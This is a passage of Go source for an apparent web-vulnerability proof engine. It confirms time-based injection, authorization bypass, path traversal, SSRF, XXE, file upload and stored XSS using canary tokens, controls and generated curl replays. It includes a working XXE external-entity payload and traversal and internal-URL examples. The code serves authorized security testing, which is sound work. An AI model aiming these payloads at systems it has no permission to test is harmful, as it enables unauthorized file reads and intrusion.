		rec.Observed = "the second payload request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed += 2
	rec.Response = proofResponse(p1)
	rec.Samples = append(rec.Samples,
		ProofSample{Kind: "payload", URL: payloadURL, Status: p1.Status, Millis: p1.Millis},
		ProofSample{Kind: "payload", URL: payloadURL, Status: p2.Status, Millis: p2.Millis})

	slowest := minMillis(p1.Millis, p2.Millis)
	diff := slowest - base
	if diff < required {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("the payload answered in %dms and %dms against a control of %dms and %dms: the slowest sample is %dms above the slowest control, and this proof needs %dms (the control's own spread was %dms)",
			p1.Millis, p2.Millis, c1.Millis, c2.Millis, diff, required, spread)
		rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the delay payload answered in %dms and %dms against a control of %dms and %dms, so both samples are at least %dms above the slowest control and the control's own spread was %dms",
		p1.Millis, p2.Millis, c1.Millis, c2.Millis, diff, spread)
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; the sleep adds no state to the target"
	return rec, nil
}

// sessionHash is the short label a record keeps for a session, so a person can
// tell two sessions apart without a cookie landing in the log.
func sessionHash(v string) string {
	sum := sha256.Sum256([]byte(v))
	return hex.EncodeToString(sum[:])[:12]
}

// hdrName and hdrValue read back the single header a session map holds, so the
// record can name the session by the same short hash wherever it is used.
func hdrName(m map[string]string) string {
	for k := range m {
		return k
	}
	return ""
}

func hdrValue(m map[string]string) string { return m[hdrName(m)] }

// session is the one header a session file asks the prover to send.
type session struct {
	header string
	value  string
	// self is the account's own identifier, read from a line the tool strips
	// before sending. Without it the class cannot tell "another user's record"
	// from "my own record", and a request for your own object would read as a
	// leak.
	self string
}

func (s session) label() string { return sessionHash(s.header + ": " + s.value) }

// readSession reads one session out of a file. The file holds either a bare
// Cookie value (so a line copied out of a browser works as it is) or a whole
// header line such as "Authorization: Bearer ...". The header name matters
// because apps disagree about how a session travels: some read a cookie, some
// read a bearer token, and a class that can only send cookies cannot measure
// the second kind at all.
func readSession(path string) (session, error) {
	b, err := os.ReadFile(path)
	if err != nil {
		return session{}, err
	}
	out := session{header: "Cookie"}
	for _, line := range strings.Split(string(b), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		lower := strings.ToLower(line)
		if strings.HasPrefix(lower, "x-eino-self:") {
			out.self = strings.TrimSpace(line[len("x-eino-self:"):])
			continue
		}
		v := line
		name := "Cookie"
		if i := strings.Index(v, ":"); i > 0 && !strings.ContainsAny(v[:i], " =;") {
			name = strings.TrimSpace(v[:i])
			v = strings.TrimSpace(v[i+1:])
		}
		out.header, out.value = name, v
	}
	if out.value == "" {
		return session{}, fmt.Errorf("the file holds no session value")
	}
	return out, nil
}

// proveAuthz asks whether one session can read another session's object. Both
// halves have to be true: the sessions must be different, and the two answers
// must be the same bytes. Anything else is a page that behaves, and the record
// says which way it behaved.
func (p *Prover) proveAuthz(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	if t.SessionA == "" || t.SessionB == "" {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.authz needs two session files, one for the account asking and one for the account that owns the object")
	}
	a, err := readSession(t.SessionA)
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: reading session A: %v", err)
	}
	b, err := readSession(t.SessionB)
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: reading session B: %v", err)
	}
	labelA, labelB := a.label(), b.label()
	if a.header+": "+a.value == b.header+": "+b.value {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: both session files hold the same session (%s); comparing an account with itself proves nothing", labelA)
	}

	// A redirect is an answer here: chasing it to a login page would hide the
	// status that says the session was refused.
	anon, err := p.getWith(ctx, t.URL, GetOptions{NoFollow: true})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the anonymous request failed: " + err.Error()
		return rec, nil
	}
	asA, err := p.getWith(ctx, t.URL, GetOptions{Headers: map[string]string{a.header: a.value}, NoFollow: true})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the request as session A failed: " + err.Error()
		return rec, nil
	}
	asB, err := p.getWith(ctx, t.URL, GetOptions{Headers: map[string]string{b.header: b.value}, NoFollow: true})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the request as session B failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed = 3
	rec.Control = ProofRequest{Method: "GET", URL: t.URL, Note: "anonymous, no session"}
	rec.ControlRes = proofResponse(anon)
	rec.Request = ProofRequest{Method: "GET", URL: t.URL, Note: "as session A (" + labelA + ") and session B (" + labelB + ") in the " + a.header + " header"}
	rec.Response = proofResponse(asA)
	rec.Replay = "curl -sSi -H " + shQuote(a.header+": <session A>") + " " + shQuote(t.URL)

	switch {
	case asA.Status != 200:
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("session A got %d%s, so there is no object to compare; a refusal is the correct answer here", asA.Status, locationSuffix(asA))
	case asB.Status != 200:
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("the owning session got %d%s, so the object was not readable by its owner and nothing was bypassed", asB.Status, locationSuffix(asB))
	case asA.Hash == anon.Hash:
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "session A saw exactly what an anonymous visitor saw, so either the session was not accepted or the page is public"
	case asA.Hash != asB.Hash:
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "the two sessions got different pages, which is what a correct authorization check looks like"
	default:
		rec.Outcome = OutcomeConfirmed
		rec.Observed = fmt.Sprintf("session A (%s) received the same bytes as the owning session B (%s) on %s, while the anonymous request received something else", labelA, labelB, t.URL)
	}
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written"
	return rec, nil
}

// locationSuffix names where a non-200 answer pointed, so a redirect to a
// login page is visible in the record instead of hidden behind the status.
func locationSuffix(r HTTPResult) string {
	if strings.TrimSpace(r.Location) == "" {
		return ""
	}
	return " (Location: " + strings.TrimSpace(r.Location) + ")"
}

// headerRules are the headers a measurement reports. The list is a report, not
// a rule set: a missing header is not a finding unless the plan gives it one,
// so this class never confirms and never stores.
var headerRules = []string{
	"Strict-Transport-Security",
	"Content-Security-Policy",
	"X-Frame-Options",
	"X-Content-Type-Options",
	"Referrer-Policy",
	"Permissions-Policy",
}

// proveHeaders measures the headers and the certificate as they are.
func (p *Prover) proveHeaders(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	r, err := p.get(ctx, t.URL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed = 1
	rec.Request = ProofRequest{Method: "GET", URL: t.URL, Note: "one request, headers read as they are"}
	rec.Response = proofResponse(r)
	rec.Replay = "curl -sSi " + shQuote(t.URL)

	u, _ := url.Parse(t.URL)
	path := "/"
	if u != nil && u.Path != "" {
		path = u.Path
	}
	measured := []string{fmt.Sprintf("measured on %s only; a header set on this path is not a claim about the whole site", path)}
	for _, h := range headerRules {
		if v := r.Headers[h]; v != "" {
			measured = append(measured, h+": "+v)
		} else {
			measured = append(measured, h+": not set on this answer")
		}
	}
	if u != nil && u.Scheme == "https" {
		facts, terr := tlsFacts(t.URL)
		if terr != nil {
			measured = append(measured, "certificate: could not be read: "+terr.Error())
		} else {
			measured = append(measured, facts...)
		}
	} else {
		measured = append(measured, "certificate: the url is plain http, so there is no certificate to read")
	}
	rec.Measured = measured
	rec.Outcome = OutcomeObserved
	rec.Observed = "the headers and the certificate were read as they are; this is a measurement, not a finding, so nothing was stored"
	rec.Reversible, rec.ReversibleWhy = true, "one GET; nothing was written"
	return rec, nil
}

// tlsFacts reads the leaf certificate a host presents. The name is checked
// against the host; the chain is not validated here and the record says so
// instead of implying a trust decision.
func tlsFacts(rawURL string) ([]string, error) {
	u, err := url.Parse(rawURL)
	if err != nil {
		return nil, err
	}
	host := u.Hostname()
	port := u.Port()
	if port == "" {
		port = "443"
	}
	d := &tls.Dialer{Config: &tls.Config{ServerName: host, InsecureSkipVerify: true}}
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	conn, err := d.DialContext(ctx, "tcp", net.JoinHostPort(host, port))
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	tc, ok := conn.(*tls.Conn)
	if !ok {
		return nil, fmt.Errorf("not a tls connection")
	}
	st := tc.ConnectionState()
	out := []string{fmt.Sprintf("certificate: %s from %s, expires %s, version %s, cipher %s",
		st.PeerCertificates[0].Subject.CommonName, st.PeerCertificates[0].Issuer.CommonName,
		st.PeerCertificates[0].NotAfter.Format("2006-01-02"), tls.VersionName(st.Version), tls.CipherSuiteName(st.CipherSuite))}
	if err := st.PeerCertificates[0].VerifyHostname(host); err != nil {
		out = append(out, "certificate: the name does not match "+host+": "+err.Error())
	} else {
		out = append(out, "certificate: the name matches "+host+"; the chain was not validated in this check")
	}
	return out, nil
}

// proveRead proves a file read through the parameter by finding a canary token
// that was planted in a file on the target. The token is what separates a read
// from a page that echoes the path: a page that repeats our input cannot
// produce a token that only lives in the file.
func (p *Prover) proveRead(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	if strings.TrimSpace(t.Canary) == "" {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.traversal needs the canary token that was planted in the file, so a read can be told apart from a page that echoes the path")
	}
	if strings.TrimSpace(t.Payload) == "" {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.traversal needs the path to send (--payload), for example ../../../../tmp/eino-canary.txt")
	}
	controlURL, err := baselineURL(t)
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, err
	}
	payloadURL := withParam(t.URL, t.Param, t.Payload)
	rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "read " + t.Payload + " in " + t.Param}
	rec.Replay = "curl -sS " + shQuote(payloadURL)

	control, err := p.get(ctx, controlURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the control request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "control, the parameter's own value"}
	rec.ControlRes = proofResponse(control)
	if strings.Contains(control.Body, t.Canary) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the control already contains the canary token, so a read would prove nothing"
		rec.Reversible, rec.ReversibleWhy = true, "no effect was claimed"
		return rec, nil
	}

	first, err := p.get(ctx, payloadURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the payload request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Response = proofResponse(first)
	if first.Hash == control.Hash {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = "the path returned exactly the page the control returned, so nothing was read through the parameter"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	if !strings.Contains(first.Body, t.Canary) {
		rec.Outcome = OutcomeNoEffect
		switch {
		case first.Status == 403 || first.Status == 401:
			rec.Observed = fmt.Sprintf("the server answered %d to the path, so it refused the read", first.Status)
		case strings.Contains(first.Body, t.Payload):
			rec.Observed = "the path came back in the page but the file did not, so the parameter is reflected and nothing was read"
		case first.Status >= 500:
			rec.Observed = fmt.Sprintf("the server answered %d, which is an error and not a read", first.Status)
		default:
			rec.Observed = "the canary token did not come back, so the file was not read"
		}
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}

	second, err := p.get(ctx, payloadURL)
	rec.BudgetUsed++
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = "the canary token came back once and the repeat failed: " + err.Error()
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	if !strings.Contains(second.Body, t.Canary) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the canary token came back once and not on the repeat, so the read is not stable"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the parameter %s read %s: the canary token planted in that file came back in the page, twice, and the control without our path did not contain it", t.Param, t.Payload)
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; nothing was written and no state changed"
	return rec, nil
}

// gqlQuery is the smallest introspection query that proves the schema endpoint
// answers: it names the root query type and reads no data.
const gqlQuery = "{__schema{queryType{name}}}"

// gqlAnswer is what an introspection answer looks like when it worked, and when
// it failed, so the two are never confused.
type gqlAnswer struct {
	Data *struct {
		Schema *struct {
			QueryType *struct {
				Name string `json:"name"`
			} `json:"queryType"`
		} `json:"__schema"`
	} `json:"data"`
	Errors []struct {
		Message string `json:"message"`
	} `json:"errors"`
}

func (g gqlAnswer) schemaName() string {
	if g.Data == nil || g.Data.Schema == nil || g.Data.Schema.QueryType == nil {
		return ""
	}
	return g.Data.Schema.QueryType.Name
}

// proveGraphQL asks the endpoint to describe itself. A 200 is not the proof:
// the answer has to parse as JSON and carry a schema, twice.
func (p *Prover) proveGraphQL(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	controlURL, err := baselineURL(t)
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, err
	}
	payloadURL := withParam(t.URL, t.Param, gqlQuery)
	rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "introspection " + gqlQuery + " in " + t.Param}
	rec.Replay = "curl -sS " + shQuote(payloadURL)

	control, err := p.get(ctx, controlURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the control request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "control, the parameter's own value"}
	rec.ControlRes = proofResponse(control)

	first, err := p.get(ctx, payloadURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the introspection request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Response = proofResponse(first)

	var answer gqlAnswer
	if err := json.Unmarshal([]byte(first.Body), &answer); err != nil {
		rec.Outcome = OutcomeNoEffect
		if strings.Contains(strings.ToLower(first.Body), "<html") {
			rec.Observed = "the answer was an HTML page, not a JSON answer, so this endpoint does not speak GraphQL on this parameter"
		} else {
			rec.Observed = "the answer did not parse as JSON, so it is not a GraphQL answer"
		}
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	if name := answer.schemaName(); name == "" {
		rec.Outcome = OutcomeNoEffect
		switch {
		case len(answer.Errors) > 0:
			rec.Observed = "the endpoint answered with a GraphQL error and no schema: " + truncate(answer.Errors[0].Message, 200)
		default:
			rec.Observed = "the answer was JSON but carried no __schema, so introspection is not answering"
		}
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}

	second, err := p.get(ctx, payloadURL)
	rec.BudgetUsed++
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = "the schema came back once and the repeat failed: " + err.Error()
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	var again gqlAnswer
	if err := json.Unmarshal([]byte(second.Body), &again); err != nil || again.schemaName() == "" {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the schema came back once and not on the repeat, so the answer is not stable"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("introspection answered twice on %s: the schema names %s as the root query type. This proves the schema is readable; it does not by itself prove that any data query is allowed", t.Param, again.schemaName())
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; introspection reads the schema and touches no data"
	return rec, nil
}

// truncate keeps an error message short enough to sit in a record.
func truncate(s string, n int) string {
	s = strings.TrimSpace(s)
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}

// proveUpload posts one canary text file and tries to read it back. The file is
// plain text on purpose: the proof is that the server took it and serves it,
// not that anything can be run. Without a URL to read it back from, the best it
// can say is likely.
func (p *Prover) proveUpload(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	token := p.marker()
	ext := strings.TrimPrefix(strings.ToLower(strings.TrimSpace(t.FileExt)), ".")
	if ext == "" {
		ext = "txt"
	}
	filename := "eino-canary-" + token + "." + ext
	contentType := "text/plain"
	switch ext {
	case "pdf":
		contentType = "application/pdf"
	case "xml":
		contentType = "text/xml"
	case "zip":
		contentType = "application/zip"
	case "json":
		contentType = "application/json"
	case "html":
		contentType = "text/html"
	}
	field := strings.TrimSpace(t.Param)
	if field == "" {
		field = "file"
	}
	content := "eino canary " + token + "\nplain text, not executable\n"
	if ext == "pdf" {
		// An app that sniffs the file's own bytes rejects text with a pdf name, so
		// the payload is the smallest thing that is really a pdf: a header, the
		// token in a comment, and a trailer. Nothing in it is executable.
		content = "%PDF-1.4\n% eino canary " + token + "\n1 0 obj<<>>endobj\ntrailer<<>>\n%%EOF\n"
	}

	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	fw, err := mw.CreatePart(map[string][]string{
		"Content-Disposition": {"form-data; name=\"" + field + "\"; filename=\"" + filename + "\""},
		"Content-Type":        {contentType},
	})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "building the upload failed: " + err.Error()
		return rec, nil
	}
	if _, err := fw.Write([]byte(content)); err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "building the upload failed: " + err.Error()
		return rec, nil
	}
	mw.Close()

	// An authenticated upload is most real targets, not a detail of one app:
	// the class takes the session file the same way authz does, and the
	// read-back uses the second one when it is given.
	upHdr := map[string]string{}
	if strings.TrimSpace(t.SessionA) != "" {
		v, err := readSession(t.SessionA)
		if err != nil {
			rec.Outcome = OutcomeRefused
			return rec, fmt.Errorf("proof: reading the upload session: %v", err)
		}
		upHdr[v.header] = v.value
	}
	backHdr := upHdr
	if strings.TrimSpace(t.SessionB) != "" {
		v, err := readSession(t.SessionB)
		if err != nil {
			rec.Outcome = OutcomeRefused
			return rec, fmt.Errorf("proof: reading the read-back session: %v", err)
		}
		backHdr = map[string]string{v.header: v.value}
	}
	posted, err := p.getWith(ctx, t.URL, GetOptions{Method: "POST", Body: buf.Bytes(), ContentType: mw.FormDataContentType(), Headers: upHdr})
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the upload request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Request = ProofRequest{Method: "POST", URL: t.URL, Note: "multipart upload of " + filename + " in field " + field + " (" + contentType + ")"}
	rec.Response = proofResponse(posted)
	// The replay has to run on the operator's machine as it stands: the file is
	// created by the command itself and piped in, because a name printed in the
	// record is not a file anyone has.
	printable := strings.ReplaceAll(content, "\n", "\\n")
	rec.Replay = "printf " + shQuote(printable) + " | curl -sSi -F " +
		shQuote(field+"=@-;filename="+filename+";type="+contentType) + " " + shQuote(t.URL)

	// Where the file should be readable from. A directory gets the file name
	// appended, and {name} anywhere else is replaced by it, so the operator does
	// not have to know the random name we generated.
	back := strings.TrimSpace(t.Payload)
	if strings.HasSuffix(back, "/") {
		back += filename
	}
	back = strings.ReplaceAll(back, "{name}", filename)
	if back == "" {
		rec.Outcome = OutcomeLikely
		rec.Observed = fmt.Sprintf("the server answered the upload with %d, but no URL was given to read the file back from, so acceptance alone is not proof that it was stored", posted.Status)
		rec.Reversible, rec.ReversibleWhy = true, "one plain text file was posted; nothing was executed and nothing was deleted"
		return rec, nil
	}
	first, err := p.getWith(ctx, back, GetOptions{Headers: backHdr})
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = fmt.Sprintf("the server answered the upload with %d, and the file could not be read back: %v", posted.Status, err)
		rec.Reversible, rec.ReversibleWhy = true, "one plain text file was posted; nothing was executed"
		return rec, nil
	}
	rec.BudgetUsed++
	if !strings.Contains(first.Body, token) {
		rec.Outcome = OutcomeNoEffect
		rec.Observed = fmt.Sprintf("the server answered the upload with %d, but %s did not serve the file back, so nothing was stored where it says", posted.Status, back)
		rec.Reversible, rec.ReversibleWhy = true, "one plain text file was posted; nothing was executed"
		return rec, nil
	}
	second, err := p.getWith(ctx, back, GetOptions{Headers: backHdr})
	rec.BudgetUsed++
	if err != nil || !strings.Contains(second.Body, token) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the file was readable once and not on the repeat, so it is not stably stored"
		rec.Reversible, rec.ReversibleWhy = true, "one plain text file was posted; nothing was executed"
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the server accepted %s (%d) and served it back at %s twice with our token in it; the file is plain text, so nothing executed", filename, posted.Status, back)
	rec.Reversible, rec.ReversibleWhy = true, "one plain text file was posted and read back; nothing was executed and nothing was deleted"
	return rec, nil
}

// proveSSRF asks whether the parameter fetches a URL. The confirmation path
// that works with no listener is the answer carrying the token from an internal
// target or a planted file; the out-of-band variant is second and is never
// reported as confirmed without a listener to see the callback.
func (p *Prover) proveSSRF(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	internal := strings.TrimSpace(t.Payload)
	if internal == "" {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.ssrf needs the internal url to fetch (--payload), for example http://127.0.0.1:8080/status")
	}
	canary := strings.TrimSpace(t.Canary)
	controlURL, err := baselineURL(t)
	if err != nil {
		rec.Outcome = OutcomeRefused
		return rec, err
	}
	payloadURL := withParam(t.URL, t.Param, internal)
	rec.Request = ProofRequest{Method: "GET", URL: payloadURL, Note: "fetch " + internal + " in " + t.Param}
	rec.Replay = "curl -sS " + shQuote(payloadURL)

	control, err := p.get(ctx, controlURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the control request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "GET", URL: controlURL, Note: "control, the parameter's own value"}
	rec.ControlRes = proofResponse(control)
	if canary != "" && strings.Contains(control.Body, canary) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the control already contains the canary token, so a fetch would prove nothing"
		rec.Reversible, rec.ReversibleWhy = true, "no effect was claimed"
		return rec, nil
	}

	first, err := p.get(ctx, payloadURL)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the fetch request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Response = proofResponse(first)

	// The out-of-band variant: no canary means there is nothing to look for in
	// the answer, so the best this can say is that a callback was attempted.
	if canary == "" {
		rec.Outcome = OutcomeLikely
		rec.Observed = "a request naming " + internal + " was answered with " + fmt.Sprint(first.Status) + "; whether the target fetched it can only be seen at a listener, and this check has none, so it is likely at most"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}

	if !strings.Contains(first.Body, canary) {
		rec.Outcome = OutcomeNoEffect
		switch {
		case first.Status == 403 || first.Status == 401:
			rec.Observed = fmt.Sprintf("the server answered %d to the url, so it refused the fetch", first.Status)
		case strings.Contains(first.Body, internal):
			rec.Observed = "the url came back in the page but nothing from the internal target did, so the parameter is reflected and not fetched"
		default:
			rec.Observed = "the answer carried nothing from the internal target"
		}
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}

	second, err := p.get(ctx, payloadURL)
	rec.BudgetUsed++
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = "the internal content came back once and the repeat failed: " + err.Error()
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	if !strings.Contains(second.Body, canary) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the internal content came back once and not on the repeat, so the fetch is not stable"
		rec.Reversible, rec.ReversibleWhy = true, "only a GET was sent; nothing was written"
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the parameter %s fetched %s: its content came back in the answer twice, and the control without our url did not contain it", t.Param, internal)
	rec.Reversible, rec.ReversibleWhy = true, "only GET requests were sent; the internal target was read, nothing was written"
	return rec, nil
}

// proveXXE asks whether the XML parser resolves an external entity. The
// document carries an internal entity as well, so a parser that resolves
// internal entities and not external ones says exactly that instead of looking
// like a parser with entities off.
func (p *Prover) proveXXE(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	file := strings.TrimSpace(t.Payload)
	canary := strings.TrimSpace(t.Canary)
	if file == "" || canary == "" {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.xxe needs the file to read (--payload, for example /tmp/eino-canary.txt) and the token planted in it (--canary)")
	}
	inner := p.marker() + "-inner"
	payload := `<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY inner "` + inner + `"><!ENTITY xxe SYSTEM "file://` + file + `">]>
<r><a>&inner;</a><b>&xxe;</b></r>`
	controlDoc := `<?xml version="1.0"?>
<r><a>plain</a><b>plain</b></r>`

	send := func(doc string) (HTTPResult, error) {
		return p.getWith(ctx, t.URL, GetOptions{Method: "POST", Body: []byte(doc), ContentType: "application/xml"})
	}
	rec.Request = ProofRequest{Method: "POST", URL: t.URL, Note: "xml with an external entity pointing at " + file}
	rec.Replay = "printf " + shQuote(strings.ReplaceAll(payload, "\n", "\\n")) + " | curl -sSi -H " + shQuote("Content-Type: application/xml") + " --data-binary @- " + shQuote(t.URL)

	control, err := send(controlDoc)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the control request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Control = ProofRequest{Method: "POST", URL: t.URL, Note: "control, a document with no entities"}
	rec.ControlRes = proofResponse(control)
	if strings.Contains(control.Body, canary) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the control already contains the canary token, so an entity read would prove nothing"
		rec.Reversible, rec.ReversibleWhy = true, "no effect was claimed"
		return rec, nil
	}

	first, err := send(payload)
	if err != nil {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the payload request failed: " + err.Error()
		return rec, nil
	}
	rec.BudgetUsed++
	rec.Response = proofResponse(first)

	if !strings.Contains(first.Body, canary) {
		rec.Outcome = OutcomeNoEffect
		switch {
		// The declaration itself coming back means the document was echoed, not
		// parsed: that is the disabled-parser shape.
		case strings.Contains(first.Body, "<!ENTITY"):
			rec.Observed = "the document came back with its entity declaration intact, so entities are disabled in this parser"
		case strings.Contains(first.Body, inner):
			rec.Observed = "the internal entity resolved and the external one did not, so the parser refuses external entities"
		case strings.Contains(first.Body, "&xxe;") || strings.Contains(first.Body, "file://"):
			rec.Observed = "the entity text came back unexpanded, so entities are disabled in this parser"
		case first.Status >= 400:
			rec.Observed = fmt.Sprintf("the document was rejected with %d, which is not a read", first.Status)
		case strings.Contains(first.Body, "<!DOCTYPE") || strings.Contains(first.Body, "<r>"):
			rec.Observed = "the answer echoed the document but the entity was not resolved"
		default:
			rec.Observed = "the canary token did not come back, so the file was not read"
		}
		rec.Reversible, rec.ReversibleWhy = true, "one POST was sent; nothing was written"
		return rec, nil
	}

	second, err := send(payload)
	rec.BudgetUsed++
	if err != nil {
		rec.Outcome = OutcomeLikely
		rec.Observed = "the canary came back once and the repeat failed: " + err.Error()
		rec.Reversible, rec.ReversibleWhy = true, "one POST was sent; nothing was written"
		return rec, nil
	}
	if !strings.Contains(second.Body, canary) {
		rec.Outcome = OutcomeInconclusive
		rec.Observed = "the canary came back once and not on the repeat, so the read is not stable"
		rec.Reversible, rec.ReversibleWhy = true, "one POST was sent; nothing was written"
		return rec, nil
	}
	rec.Outcome = OutcomeConfirmed
	rec.Observed = fmt.Sprintf("the parser resolved an external entity: the token from %s came back in the answer twice, and a document with no entities did not contain it", file)
	rec.Reversible, rec.ReversibleWhy = true, "two POSTs of a read-only document; nothing was written"
	return rec, nil
}

// proveWrite posts a marker into one field and reads it back from a second page.
// The marker is what makes it a finding: a page that echoes our own post back is
// not stored, and an escaped marker is not script.
func (p *Prover) proveWrite(ctx context.Context, t ProofTarget, rec ProofRecord) (ProofRecord, error) {
	back := strings.TrimSpace(t.Payload)
	if back == "" {
		rec.Outcome = OutcomeRefused
		return rec, fmt.Errorf("proof: proof.storedxss needs the page to read the value back from (--payload), for example http://host/profile")
	}
	token := p.marker()
	marker := "<" + token + ">"
	escaped := "&lt;" + token + "&gt;"
	field := strings.TrimSpace(t.Param)
	if field == "" {
		field = "comment"
	}

	// The write and the read are two different sessions when the operator gives
	// them: one account stores the value, another one sees it.
	writerHdr := map[string]string{}
	readerHdr := map[string]string{}
	sessions := "no session was given, so the write and the read used no session"
	if strings.TrimSpace(t.SessionA) != "" {
		v, err := readSession(t.SessionA)
		if err != nil {
			rec.Outcome = OutcomeRefused
			return rec, fmt.Errorf("proof: reading the writing session: %v", err)
		}
		writerHdr[v.header] = v.value
	}
	if strings.TrimSpace(t.SessionB) != "" {
		v, err := readSession(t.SessionB)
		if err != nil {
			rec.Outcome = OutcomeRefused
			return rec, fmt.Errorf("proof: reading the reading session: %v", err)
		}
		readerHdr[v.header] = v.value
	}
	if len(writerHdr) > 0 && len(readerHdr) > 0 {
		la, lb := session{header: hdrName(writerHdr), value: hdrValue(writerHdr)}.label(), session{header: hdrName(readerHdr), value: hdrValue(readerHdr)}.label()
		sessions = "written as session " + la + " and read as session " + lb
		if la == lb {
